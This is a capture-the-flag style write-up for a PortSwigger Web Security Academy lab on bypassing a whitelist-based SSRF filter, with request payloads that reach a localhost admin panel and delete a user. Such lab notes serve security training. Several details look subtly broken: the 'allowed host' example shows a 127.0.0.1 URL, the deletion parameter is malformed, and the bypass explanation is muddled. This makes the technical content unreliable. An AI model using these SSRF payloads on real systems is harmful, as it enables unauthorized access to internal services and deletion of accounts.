---
title: "SSRF with Whitelist-Based Filtering | PortSwigger"
description: >-
  SSRF with Whitelist-Based Filtering notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: server
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SSRF with Whitelist-Based Filtering

### SSRF with Whitelist-based Input Filter

{% embed URL="https://portswigger.net/web-security/SSRF/lab-SSRF-with-whitelist-filter" %}

The stock check feature sends requests to an internal system. /
The objective is to modify the URL used in the `stockApi` parameter to reach the administration interface located at `HTTP://localhost/admin`, then delete the user **carlos**. /
The developer has put in place an anti-SSRF defense based on a **whitelist of authorized hosts**, which must be bypassed.

```javascript
stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1%26storeId=1
```

#### **Filter Analysis**

The application only allows requests to the following host:

```bash
stockApi=http://127.0.0.1/admin
```

<figure><img src="../../.gitbook/assets/image (335).png" alt=""><figcaption></figcaption></figure>

If we change the URL to `localhost` or an internal address, we get the error:

External stock check host must be stock.weliketoshop.net

#### **Bypassing the Whitelist**

The idea is to use the `username:password@host` syntax in URLs. /
This method allows us to **force the host validated by the whitelist to appear in the "authority"** part, while actually directing the request to `localhost`.

```bash
http://username:password@website.com
```

Payload used:

```bash
stockApi=http://localhost:80%252f@stock.weliketoshop.net:8080
```

With `/` (`%252f`) double encoding, the server correctly interprets the part redirected to `localhost`.

This allows access to the internal administration panel.

<figure><img src="../../.gitbook/assets/image (336).png" alt=""><figcaption></figcaption></figure>

#### **Deletion of the Carlos User**

Once the bypass is functional, the removal URL is called directly:

{% code overflow="wrap" %}
```bash
stockApi=http://localhost:80%252f@stock.weliketoshop.net:8080/admin?delete=username=carlos
```
{% endcode %}
